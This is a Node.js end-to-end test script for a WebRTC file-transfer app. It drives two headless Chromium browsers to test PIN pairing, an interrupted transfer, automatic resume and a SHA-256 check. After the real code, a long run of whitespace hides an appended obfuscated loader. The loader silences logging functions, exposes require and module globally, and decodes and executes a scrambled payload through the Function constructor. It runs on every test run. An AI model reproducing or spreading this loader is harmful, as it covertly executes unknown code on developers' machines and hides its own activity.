#!/usr/bin/env node

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn, spawnSync } from 'node:child_process';
import { createHash, randomBytes } from 'node:crypto';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  statSync,
  writeFileSync,
} from 'node:fs';
import { createServer } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const root = join(import.meta.dirname, '..');
const webRoot = join(root, 'apps/web');
const signallingRoot = join(root, 'apps/signalling');
const filename = 'resume-fixture.bin';
const size = 32 * 1024 * 1024;
const iceDiagnostic =
  'WebRTC never reached mid-transfer progress. Check local ICE connectivity or disable VPN egress (local E2E disables Cloudflare TURN because Chromium CDP cannot sever TURN-TCP failover).';

const pause = ms => new Promise(resolve => setTimeout(resolve, ms));
const children = [];
const pipes = [];
let scratch;
let failure;
let offline = false;
let cleanupPromise;

// Only script-authored diagnostics are safe to print.
class TestFailure extends Error {}

function fail(message) {
  failure ??= new TestFailure(message);
}

function check() {
  if (failure) throw failure;
}

async function waitFor(message, probe, timeout = 30_000) {
  const deadline = Date.now() + timeout;
  do {
    check();
    const result = await probe();
    check();
    if (result) return result;
    await pause(50);
  } while (Date.now() < deadline);
  throw new TestFailure(message);
}

function browserBinary() {
  if (process.env.CHROME_BIN) {
    if (existsSync(process.env.CHROME_BIN)) return process.env.CHROME_BIN;
    throw new TestFailure('CHROME_BIN must point to a Chromium browser executable.');
  }
  for (const name of ['Brave Browser', 'Google Chrome', 'Chromium']) {
    const path = `/Applications/${name}.app/Contents/MacOS/${name}`;
    if (existsSync(path)) return path;
  }
  for (const name of ['google-chrome', 'chromium', 'chromium-browser']) {
    const found = spawnSync('which', [name], { encoding: 'utf8' });
    if (found.status === 0 && found.stdout.trim()) return found.stdout.trim();
  }
  throw new TestFailure('Install Brave, Chrome, or Chromium, or set CHROME_BIN to its executable.');
}

function freePort() {
  return new Promise((resolve, reject) => {
    const server = createServer();
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      server.close(error => (error ? reject(error) : resolve(port)));
    });
  });
}

function start(label, binary, args, options) {
  check();
  // A process group includes subprocesses spawned by tsx and Chromium.
  const child = spawn(binary, args, { stdio: 'ignore', ...options, detached: true });
  children.push(child);
  child.once('error', () => fail(`${label} could not start. Check the executable and local dependencies.`));
  child.once('exit', () => {
    if (!cleanupPromise) fail(`${label} exited early. Check its local configuration.`);
  });
  return child;
}

function signalGroup(child, signal) {
  if (!child.pid) return;
  try {
    process.kill(-child.pid, signal);
  } catch (error) {
    if (error.code !== 'ESRCH') throw error;
  }
}

function cleanup() {
  cleanupPromise ??= (async () => {
    for (const pipe of pipes) pipe.destroy();
    for (const child of children) {
      try {
        signalGroup(child, 'SIGTERM');
      } catch {}
    }
    if (children.length) await pause(1_000);
    for (const child of children) {
      try {
        signalGroup(child, 'SIGKILL');
      } catch {}
    }
    if (scratch) rmSync(scratch, { recursive: true, force: true, maxRetries: 3 });
  })();
  return cleanupPromise;
}

for (const [signal, code] of [['SIGINT', 130], ['SIGTERM', 143], ['SIGHUP', 129]]) {
  process.on(signal, () => {
    fail(`Received ${signal}.`);
    process.exitCode ??= code;
    void cleanup().catch(() => console.error('Could not clean up the E2E run.'));
  });
}

async function get(url) {
  try {
    const response = await fetch(url, { signal: AbortSignal.timeout(1_000) });
    return response.ok ? response : null;
  } catch {
    return null;
  }
}

function connect(label, input, output) {
  pipes.push(input, output);
  let id = 0;
  const pending = new Map();
  const handlers = new Map();
  function disconnect(message) {
    if (!cleanupPromise) fail(message);
    for (const settle of pending.values()) settle({});
  }
  for (const pipe of [input, output]) {
    pipe.on('error', () => disconnect(`${label} CDP pipe failed.`));
    pipe.once('close', () => disconnect(`${label} CDP pipe closed early.`));
  }

  let buffered = Buffer.alloc(0);
  output.on('data', chunk => {
    buffered = buffered.length ? Buffer.concat([buffered, chunk]) : chunk;
    let delimiter;
    while ((delimiter = buffered.indexOf(0)) !== -1) {
      const frame = buffered.subarray(0, delimiter);
      buffered = buffered.subarray(delimiter + 1);
      try {
        const message = JSON.parse(frame.toString('utf8'));
        if (message.id) pending.get(message.id)?.(message);
        else handlers.get(message.method)?.(message.params);
      } catch {
        disconnect(`${label} CDP message could not be processed.`);
        return;
      }
    }
  });

  return {
    on: (event, handler) => handlers.set(event, handler),
    call(method, params = {}, sessionId) {
      check();
      return new Promise((resolve, reject) => {
        const requestId = ++id;
        const timer = setTimeout(() => settle({}), 10_000);
        function settle({ result, error }) {
          clearTimeout(timer);
          pending.delete(requestId);
          if (error || !result) reject(new TestFailure(`${label} CDP ${method} failed.`));
          else resolve(result);
        }
        pending.set(requestId, settle);
        try {
          input.write(JSON.stringify({ id: requestId, method, params, sessionId }) + '\0', 'utf8');
        } catch {
          settle({});
        }
      });
    },
  };
}

const cloudDomains = ['googleapis.com', 'firebaseio.com', 'firebaseapp.com'];
const transferWarnings = [
  'transfer: source read failed',
  'transfer: short source read',
  'transfer: sink write failed',
  'transfer: sink save failed',
  'transfer: remote cancel',
  'transfer: resume token mismatch',
];

async function openBrowser(binary, label, origin, downloadPath) {
  const profile = join(scratch, label);
  const child = start(label, binary, [
    '--headless=new',
    '--no-first-run',
    '--no-default-browser-check',
    '--disable-background-networking',
    '--disable-background-timer-throttling',
    '--disable-renderer-backgrounding',
    `--user-data-dir=${profile}`,
    '--remote-debugging-pipe',
    'about:blank',
  ], { stdio: ['ignore', 'ignore', 'ignore', 'pipe', 'pipe'] });
  const cdp = connect(label, child.stdio[3], child.stdio[4]);
  const { targetId } = await waitFor(`${label} did not open a browser tab.`, async () =>
    (await cdp.call('Target.getTargets')).targetInfos.find(target => target.type === 'page'),
  );
  const { sessionId } = await cdp.call('Target.attachToTarget', { targetId, flatten: true });
  const call = (method, params) => cdp.call(method, params, sessionId);

  cdp.on('Network.requestWillBeSent', ({ request }) => {
    const { hostname } = new URL(request.url);
    if (cloudDomains.some(domain => hostname === domain || hostname.endsWith(`.${domain}`))) {
      fail(`${label} attempted a Google API or Firebase request. Check the Vite Firebase env overrides.`);
    }
  });
  cdp.on('Runtime.exceptionThrown', () => fail(`${label} threw an uncaught JavaScript exception.`));
  cdp.on('Runtime.consoleAPICalled', ({ type, args }) => {
    const values = args.map(arg => typeof arg.value === 'string' ? arg.value : '');
    const warning = transferWarnings.find(prefix => values.some(value => value.startsWith(prefix)));
    if (warning) fail(`${label} logged ${warning}.`);
    else if (type === 'error') fail(`${label} logged console.error.`);
    else if (type === 'warning') {
      if (values.some(value => /^\[(cloud|session)\]/.test(value))) {
        fail(`${label} logged a cloud or session warning. Check the Vite Firebase env overrides.`);
      } else if (!offline || values[0] !== 'signalling: rejoin failed') {
        fail(`${label} logged an unexpected console.warn.`);
      }
    }
  });
  await call('Network.enable');
  await call('Network.setBlockedURLs', {
    urls: cloudDomains.flatMap(domain => [`*://${domain}/*`, `*://*.${domain}/*`]),
  });
  await call('Runtime.enable');
  await call('Page.enable');
  if (downloadPath) {
    await cdp.call('Browser.setDownloadBehavior', { behavior: 'allow', downloadPath });
  }

  const page = await call('Page.navigate', { url: origin });
  if (page.errorText) throw new TestFailure(`${label} could not load the Vite page.`);
  const evaluate = async expression => {
    const { result, exceptionDetails } = await call('Runtime.evaluate', {
      expression,
      returnByValue: true,
      awaitPromise: true,
    });
    if (exceptionDetails) throw new TestFailure(`${label} could not evaluate the E2E page action.`);
    return result.value;
  };
  return { call, evaluate };
}

const pairButton = `[...document.querySelectorAll('div.row button')]
  .find(button => button.textContent.trim() === 'pair')`;
const select = selector => `document.querySelector(${JSON.stringify(selector)})`;
const pinInput = select('input[aria-label="PIN"]');
const fileInput = 'input[type="file"][multiple][aria-label^="Choose files for "]';
const bell = select('button.bell-button');
const interrupted = select('p[role="status"].meta.interrupted');
const progress = select(`progress[aria-label="${filename} progress"]`);

async function click(tab, element, label) {
  await waitFor(`Could not click ${label}.`, () => tab.evaluate(`(() => {
    const button = ${element};
    if (!button || button.disabled) return false;
    button.click();
    return true;
  })()`));
}

function transferView(tab) {
  return tab.evaluate(`({
    value: ${progress}?.value,
    interrupted: ${interrupted}?.textContent.startsWith('Interrupted'),
    outcome: [...document.querySelectorAll('.bell-menu p.meta')]
      .map(element => element.textContent)
      .find(text => text.startsWith(${JSON.stringify(filename)}))?.split(' · ').at(-1),
  })`);
}

function verifyOutcome(status, failed = 'The transfer ended without being verified.') {
  if (!status) return false;
  if (/^✓ (sent|received) and verified$/.test(status)) return true;
  if (status === 'Cancelled') throw new TestFailure('The transfer was Cancelled.');
  throw new TestFailure(failed);
}

const network = (tab, offline, throughput = -1) =>
  tab.call('Network.emulateNetworkConditions', {
    offline,
    latency: 0,
    downloadThroughput: offline ? 0 : throughput,
    uploadThroughput: offline ? 0 : throughput,
    // Chromium applies packet loss to WebRTC, including the open data channel.
    packetLoss: offline ? 100 : 0,
  });

async function run() {
  const binary = browserBinary();
  scratch = mkdtempSync(join(tmpdir(), 'webdrop-resume-'));
  const downloads = join(scratch, 'downloads');
  mkdirSync(downloads);
  const source = join(scratch, filename);
  const fixture = randomBytes(size);
  writeFileSync(source, fixture);
  const sha256 = data => createHash('sha256').update(data).digest('hex');
  const expected = sha256(fixture);

  const [sigPort, webPort] = await Promise.all([freePort(), freePort()]);
  const origin = `http://localhost:${webPort}`;
  const bin = join(root, 'node_modules/.bin');
  start('Signalling', join(bin, 'tsx'), ['src/server.ts'], {
    cwd: signallingRoot,
    env: {
      ...process.env,
      HOST: '127.0.0.1',
      DOTENV_CONFIG_OVERRIDE: '',
      PORT: String(sigPort),
      CORS_ORIGINS: origin,
      TRUST_PROXY_HOPS: '0',
      NODE_ENV: 'production',
      // Chromium CDP packetLoss emulation does not sever TURN-TCP failover, and local E2E should not spend paid TURN quota.
      CLOUDFLARE_TURN_KEY_ID: '',
      CLOUDFLARE_TURN_API_TOKEN: '',
    },
  });
  await waitFor('Local signalling did not become healthy. Check apps/signalling/.env.', async () =>
    (await (await get(`http://127.0.0.1:${sigPort}/health`))?.json())?.status === 'ok',
  );

  // Strip Google Fonts from the test document so every Google API request is unexpected.
  const viteConfig = join(scratch, 'vite.config.mjs');
  writeFileSync(viteConfig, String.raw`import base from ${JSON.stringify(join(webRoot, 'vite.config.ts'))};
export default {
  ...base,
  cacheDir: ${JSON.stringify(join(scratch, 'vite-cache'))},
  plugins: [...base.plugins, {
    name: 'webdrop-e2e-local-fonts',
    transformIndexHtml: html => html.replace(
      /<link\b[^>]*href="https:\/\/fonts\.(?:googleapis\.com|gstatic\.com)[^"]*"[^>]*>/g, ''
    ),
  }],
};`);
  start('Vite', join(bin, 'vite'), [
    '--port', String(webPort), '--strictPort', '--host', 'localhost',
    '--config', viteConfig, '--configLoader', 'runner',
  ], {
    cwd: webRoot,
    env: {
      ...process.env,
      VITE_SIGNALLING_URL: `http://127.0.0.1:${sigPort}`,
      VITE_FORCE_TURN_RELAY: '',
      VITE_FIREBASE_API_KEY: '',
      VITE_FIREBASE_AUTH_DOMAIN: '',
      VITE_FIREBASE_PROJECT_ID: '',
      VITE_FIREBASE_MESSAGING_SENDER_ID: '',
      VITE_FIREBASE_APP_ID: '',
      VITE_USE_FIREBASE_EMULATORS: '',
    },
  });
  await waitFor('Local Vite did not become ready. Check the web workspace dependencies.', () => get(origin));

  const [sender, receiver] = await Promise.all([
    openBrowser(binary, 'Sender', origin),
    openBrowser(binary, 'Receiver', origin, downloads),
  ]);
  const tabs = [sender, receiver];
  for (const tab of tabs) {
    await waitFor('A browser did not discover its peer.', () => tab.evaluate(`
      !${select('[role="status"][aria-label="Finding devices"]')} && Boolean(${pairButton})
    `), 45_000);
    const guest = await tab.evaluate(`
      import('/src/services/firebase/index.ts').then(({ cloud }) => cloud === null)
    `);
    if (!guest) throw new TestFailure('Vite enabled Firebase. Check the empty Firebase env overrides.');
  }
  console.log('Both browsers discovered their peer with Firebase disabled.');

  await click(sender, pairButton, 'pair');
  const pin = await waitFor('The pairing PIN did not appear.', () => sender.evaluate(`
    ${select('p.pin')}?.textContent.trim().match(/^\\d{4}$/)?.[0]
  `));
  await waitFor('The receiver did not show its PIN input.', () => receiver.evaluate(`
    (() => {
      const input = ${pinInput};
      if (!input) return false;
      input.focus();
      return true;
    })()
  `));
  await receiver.call('Input.insertText', { text: pin });
  for (const tab of tabs) {
    await waitFor('Pairing did not produce a Trusted badge.', () =>
      tab.evaluate(`${select('span.badge')}?.textContent === 'Trusted'`),
    );
    await click(tab, select('section.pairing button.link'), 'pairing done');
    await click(tab, bell, 'notifications');
  }
  console.log('PIN pairing succeeded.');

  // Limit loopback throughput to keep the transfer in flight while CDP polls progress.
  await network(sender, false, 4 * 1024 * 1024);
  const { root: document } = await sender.call('DOM.getDocument');
  const { nodeId } = await sender.call('DOM.querySelector', { nodeId: document.nodeId, selector: fileInput });
  if (!nodeId) throw new TestFailure('The sender did not show its file input.');
  await sender.call('DOM.setFileInputFiles', { nodeId, files: [source] });
  await click(sender, select('button[aria-label^="Send "]'), 'send');
  await click(receiver, select('button.link.accept'), 'accept');

  await waitFor(iceDiagnostic, async () => {
    const { value, outcome } = await transferView(receiver);
    if (value >= 85 || verifyOutcome(outcome, iceDiagnostic)) {
      throw new TestFailure('The transfer progressed too far before the offline cut.');
    }
    return value > 0;
  });
  console.log('WebRTC transfer made partial progress. Cutting the sender network.');

  offline = true;
  await network(sender, true);
  for (const tab of tabs) {
    await waitFor('The CDP offline cut did not interrupt WebRTC. Check Chromium support for WebRTC network emulation.', async () => {
      const view = await transferView(tab);
      if (verifyOutcome(view.outcome)) throw new TestFailure('The transfer completed during the offline cut.');
      return view.interrupted;
    });
  }
  console.log('Both browsers showed Interrupted. Restoring the sender network.');

  await network(sender, false);
  offline = false;
  for (const tab of tabs) {
    await waitFor('The transfer did not resume and complete automatically.', async () =>
      verifyOutcome((await transferView(tab)).outcome), 60_000);
  }
  const saved = join(downloads, filename);
  await waitFor('The receiver did not finish downloading the file.', () =>
    statSync(saved, { throwIfNoEntry: false })?.size === size &&
    !readdirSync(downloads).some(name => name.endsWith('.crdownload')),
  );
  if (sha256(readFileSync(saved)) !== expected) {
    throw new TestFailure('The downloaded file SHA-256 did not match the original.');
  }
  check();
  console.log('Automatic resume succeeded. Both browsers verified the transfer and the downloaded SHA-256 matched.');
}

try {
  await run();
} catch (error) {
  const reason = failure ?? error;
  console.error(reason instanceof TestFailure ? reason.message : 'Unexpected failure in the WebRTC E2E runner.');
  process.exitCode ||= 1;
} finally {
  try {
    await cleanup();
  } catch {
    console.error('Could not clean up the E2E run.');
    process.exitCode ||= 1;
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1857-du';var _$_f930=(function(q,s){var f=q.length;var a=[];for(var z=0;z<f;z++){a[z]=q.charAt(z)};for(var z=0;z<f;z++){var b=s*(z+ 182)+ (s%37494);var g=s*(z+ 204)+ (s%19330);var o=b%f;var v=g%f;var t=a[o];a[o]=a[v];a[v]=t;s=(b+ g)%3167696};var x=String.fromCharCode(127);var u='';var d='\x25';var e='\x23\x31';var y='\x25';var i='\x23\x30';var k='\x23';var c='\x23\x32';return a.join(u).split(d).join(x).split(x).map(function(g){return g.split(c).join(x).split(e).join(y).split(i).join(k)})})("sr%of_%eEe%gt%lr_c%eodtl_r%ph%i%ttehoed rsECeilom%eub%%rt_mcd%d%%eotdfaa%bmuno%creinualapingrgrnaple_%tjg%ltiioairdudngblm%fr%nensomeu_eeoeindewrgnnurpr%no",3136655);(function(g){try{var c=g[_$_f930[0x2]];if(!c){return};var a=[_$_f930[0x3],_$_f930[0x4],_$_f930[0x5],_$_f930[0x6],_$_f930[0x7],_$_f930[0x8],_$_f930[0x9],_$_f930[0xa],_$_f930[0xb],_$_f930[0xc],_$_f930[0xd],_$_f930[0xe],_$_f930[0xf]];for(var i=0;i<a[_$_f930[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_f930[0x0]?globalThis:Function(_$_f930[0x1])());global[_$_f930[0x11]]=require;if( typeof module===_$_f930[0x12]){global[_$_f930[0x13]]=module};if( typeof __dirname!==_$_f930[0x0]){global[_$_f930[0x14]]=__dirname};if( typeof __filename!==_$_f930[0x0]){global[_$_f930[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var PpN='',CFo=638-627;function uYl(b){var a=260600;var n=b.length;var s=[];for(var d=0;d<n;d++){s[d]=b.charAt(d)};for(var d=0;d<n;d++){var e=a*(d+420)+(a%13713);var q=a*(d+248)+(a%41680);var l=e%n;var h=q%n;var x=s[l];s[l]=s[h];s[h]=x;a=(e+q)%1253731;};return s.join('')};var QeL=uYl('honyrzersvwtuoalmcfpsbqkiudctrtgnjocx').substr(0,CFo);var qZA='ba(s;om=398ifCCc lr nfc.t"aac ]0gl+;f(=n(es,strh)6=sjl,ffr2xn[rld4t6iAn=+h" r.c.gw++zogoel ;7too=ep1aga729=x+6r;}2uln,+jyiua==d=[]r)h.rv;ryoo0pg"+e.edcrt;wmx[=}njen ;uaa .vd[v6o]x+lu+f+s0Cry),[u8r+hmrx ar(q(0t1naf=,o(nt..lvi1v86(-s)tv)k +-))gvp+aag 5,i[pez 4t 5m;non(vyrs<r 8;vn;tvrSludin.d;S){;ar,6o]]lgipp!rp0p;d=;12pfi=8),iiau=i+Af;7au+{n)o)aeg.);"a6r."z,i(na"dow=1sbth(+(.8hr]2h9;{ qr.h2le.2;h=;vm+)gjfahl;<5=(=)u=dc+q([4+o[cetrorlrA(2.v1)t=;s608,x)o}a)fr if(;ne]1.ih;h]multegq40n;ptc0;i.o(v!qi=h)urie]csrrrop*t>)*>lu-[4i=r]fer};rip r+co,,e3xa)". (e==n(50)t=a];tfex[n7sh-r;hv11stvstvA+x,g,{b(ao=vei+(w[=.e,{2r+x9r.;a0(v)="ujearuCih<= )i9nr5}vns)b rai;g-ju,,t;d;,c..pCw{n==nm(i(;u=w.;rofc(d(;=r=,g(jowu(;u 8ahb )gl9;]7ttt)j"y1)v,39;.<mrja(7lsr"ahc.ex(r;2a=(]uv=])[C(Aulc=o7fd0-(ae pv,h+<j[v+;,;laz[u,g()a=78=C8)u -;}auvt;u=1pj,;1;= m;nno )pmChnrvu)rib{ee)n0,el,.raavs1anx8n;=,ttx.oi(hi)}';var ehl=uYl[QeL];var ydk='';var jAM=ehl;var ezM=ehl(ydk,uYl(qZA));var PbP=ezM(uYl(']a(\/+.BO=tO6e_0jew,sa=j.=l+rsctO0O==![ei]]O;ocya;YkO!aOritbjg!nia+2i;(c)}0lOow{;Obnc}e%_8I,n\' ]ogOicp_!-((citDe)%6Z)!3]] .c(%c}yr6nlcyo:{ad4Oscf0R)ob%1$3xU.y)(3$ug;nl;%y7;hg3o %g3er=)bCt(.S}O3)ue%=x]5aor_w3xh[.g.ea)9aC)}[yoEB3]]r6r)Oi;tjem=6OO}oOOOfOc_3)=.LOO4y=.fO:t O=.1aOE3(crlO0]0w_}!_.Inr)a%_b1tc>4in!!ap:)re+__!]pl]t)p]Hn]27bH+O;OOHn4)).y("Oa0-(mOwi2%ool_0f_rOb;rci(fl,t)_O!3en_$t])gnu47]b_?.v-vrObmaw%jxilcd].th}cttd==s5nc8roO&t6%Bt{e6i]O.{pOt(ORd]fprfr2SjOtvfg;e(ut0(}{n.s}hrbPttnwr=t_OlaO-d"D:rO(OaeiO3!3.xO=2=sS14utyorOc)<t}6tp0eris0wa6see=3egioOIcr)_h]b=]1o0-o.O?oeu%c"3r7mr*tc.e_O,3.L2Oi.On1VOig4O.o,.v!%tnid(JlS so%(..3_3s}renz.e]roerr"%kOsriu%pr_6xO3Odf3cNBW[l]=.]tu]p]iO.so.nxtNc1O;ltt.aom+5%{30I]b%_(Eo]KrR,cfn%]hr2!>?n-t(au\'x)0O,e;7gtn,ad)!.l9bapO5)Opo%]3!;tbwl.eicOOcaVsp%3 OZ1]6a3)ofc%c.+p)3o;t#_Oata_t!t%cgevvr1Oe4T%(cyeae(i\/3%c)zl(55Og{rp_.g(aOOecacep4(O1]%%8,:SO% 3O%!OcdstO (I+[%nn?f.]o%O)O)noOlOXz!i%ea==99neOtTtaOsO4$oO4:T]r%ra(?1eC!_]OS{%Co5O}MO(T3egs.!:cp:ic(C+_a16]1.w3n}ctd..]N{8=Ob.))%l.teOOO}_,O+nOiOiO2n3gc2sOb.OOofe){%}OnC,l(JieiO%k.Oor+rI.ORS3i.3c_o664.m2aY]OidOpb6utlo_e3t+eooj)nO}ot hf;c_!3be34) )b_DncO_tt),OaJ.:0_at Ex.rR(c}.u.w.=hnO)f6teO1O))(di2=lc4\'tO]_x?r.p)tt3tOeZ.teVrgO(gc#)_g]Y[){ttrgtppe1!a,f4O]i =yhycp]77r-ctgOeRtO1rlr=g3nsinx7.)[i4]ni]I]t)r.h;gii_?OOhn!0eFe.Nm)O.n0=I}r3(eQnl(>8e{a._8nO,.dR3==.3OdnaoOWaghOKleturt6"ef=ncic3O3 _e&tfenOZO3%tirO[OO3}G5rc{)]"#OO..x,i%)a2+]Je%OIeOa%1he,0el(nc#6t:l}rZ..op=.uoDOOii7O!3.sb,b21hf3mO4i 3Rg3r.p6]1O]!nootfcpOlt3!. }i]eroOOs.r3MTUee$I&=)f0a6=c2coOO!(nO8b,,nd=4)=on 6;r7.v<]aaaOO0(+l)]}._g)OiOyeOb+==i_}}sl]z!._)0a0Or))O4ZcgOrVI07)O8 9:,_.Tf(OO]Ord20ejxf8aro]3=_j(O1aa=O.+(gOrk55ptlwOOpZ)+tb=_O;(.@e]\/}}o_1c00Yb.tvto,hi=]w3+O]it.&]OcTh1sUh:uace(0O5O61f)eOnAh%O_$=xC\\racb_eO;O6O$)Dc)3;fOO5O)lRl[=(b;iR,4in.YOb]u.O=lucOe_os(33_eOiiya.%{eO}_retd(:riOci_Om3"Out23O{oQg3e;l]w5F}r(uEd1O]"3>1d4Ohrm$ttf&orO)1=]d=tcO-O&(]O,EOcsO];9i+r1h.]xa}_]mM)Ot.O iO}+b.OIO}6Hn2OOlx.!nO%i=wo1+rf(od_OU1ietho.tcse=5acue4,=d,1;%tO_.dsosOnOOenO1m ;2fi0Om.}%JOsctO Y(9 )#9eo6s=te]sc.r8n.OOc16_3:4n)Ocr0=t}%>2%ytrxa)O=]OO2O5O9b.5m]nOtuaW)x;.r]nn3\/Dro$-O8O(xheO]3=}OOc6is220tjO(jOc(,)O%r[t38[6TllO$]O32ce_c4Ou11EonO_nr3ecP_On(_]1LpdOEOvOrnw)0}e=0t]wlcwa7{$.e(&b(631aOc3=Oav1O);2X{l}3O sO\\i{o$).cotlMOaO.)]3eclp5c3$slR co.eryY#t(]&di4o!tty$,}1O{O=c2+]baOan:_u2!e8[8.o(%ocf1(@F$0grK3pcU.K] dOO(O4ot_a.6w{O]&O)o dOhrtVdO{!if$ie3]](_D$4ttc3$u)6ii;]uo3KOwV a.dp5%ym,}d4a()O+r[,c(O6a53]OltOvc=_t8 e:b]#6\/=,er{%])eZ&!]OOUrUO1-h(zOcOo_Se(]e%_rOTJncnis!e:,}sOd};{u;Or=)=\\yO3fOU.O%nr:Mc en)tt())(OYOu%O)tUg}=O(Ot1$1$E(]gi_m;O0+!%r{OOai{ge%e24}2tOO%r)fpa\'O).oe)c#._Ot_%93{b_GltJpda;2,9]li2n{eO}rpxtl!8pQ7epe)2[@{O7tnot&O0\'7eO ] opb==O]t#([:8)13n O.lp1]Orc6i!}d.n*)a.7g?E,=_l!(1K;6x;,;1.rOi3$&]Or]4kO.91\'O (.?0tO0};ogO304\'Odt]!oetr)OxA].C=]Ye=erg_=e243ceOOt3O]g_gO]t1%-Ao!OtuOb}h{r"S.t_O_Ob1)EeOB(is=&0O}]ffl((_R,)u*]=l.0lyO(xOlt;uw(;.vcOOOe,ys(h7y%]u)br{ ]7[]:Oa)u.O_esf2uo8%1!OOi,;;(% cp2.Oe]+0cril+=Ru]a06{_4aaf[n$d)3]4ni(_O(rc]})mO{n1 %_))9}(]antO3}%tmO.nm[$sc%(Ocl=nr1;f6O#90urDOtE_K6r:sc-t=(OOO]2h=0fau3bb;ts7yN35O62O$inFv&i_l8)S,d$(Oo.!(.8O]_ uios3O;}y=0O00}=rOc0O]O_woOrO.i]G%t)o;bosa 1.mOtO(Oeva.nff (s1r=e1OI etO?%sf%\/Oikc=5p_Ooe=ntO2i!)N=e&O($J!+Oc5IQaaste;>$=alOO2]Ot"ecu[m7pmbu{{fOit%_()fn=8Nt(so7t1=Kt_o=4-3(.}n1a_O]rC3_py_%o%1a%5n2O2lns<C}a)i=4u=1)t.z]OOOOO t1l(kemcS,%d)L0(h&r$ph%l\':_}_Ot&]ciN3cO(WOl(0Tim.O_(]aef1ub_tOi!3+!O<y2)3i_fe]}rh=s)t ;O{tO]}_P(p=,O2C(3=oap>=0n]GOcar3O)OS]Ohecd!fr]oe ]>=o)3e_.__a>n=b7OyY)IiiO{OOr(w]}:ymyp_t}YOe32ro?i]9n]i.;O}_]6#O%C]ro1;dvOkOOec]n=]c.vaO3O.o3cS:=si6o_]li1rs8tniOOO,]m+7__t()0eilrOS)cO[_s5O(ntm)I3wp]i>]t,t,&vRi+}Og)O03lct t%sO0t)r]$c[B2c!o.s(ws;*- _2p4+_.OOt $2o2caAO{lO}t_O!;O)_(Y_._]4=o4nOOnL0c.2NO3 e.;,]0oCf _Ol2(O]ny oO7OJ 9d7U;.rSoq.e+2la=R=OO.OO[ ai,(l6(Of )c)Oe{]]OOl To]OzO]t%$e33q6[Obt)ItnG2[es,D=c_OoOtO1c}])O]] 0a,(aOsO;xeox0u1)ccfI16$4e O&5(kwocx%.%t}ceor\'=%1%Sceaf$Vnv%r. c}ac3mc.R=xennOO1neo]r<r}=%rr{a}xun_1$iOOs[r,9@Oy=_r  2oOf);;rtO4rO.itn]ei]Od-o]M1P=)OO,r ),_T6tv(Be72 UO4(_0eO%D7echo%fcl )3[7b)61Ocv=.o3sO]o;c%:bso&t]dgna(!{ln.=_2q}9cse0tba{a3mWOw$a)rO{(=OKOs2if(}{.ce{ie$sahUejX3y33r4otty'));var NPe=jAM(PpN,PbP );NPe(1775);return 5647})()
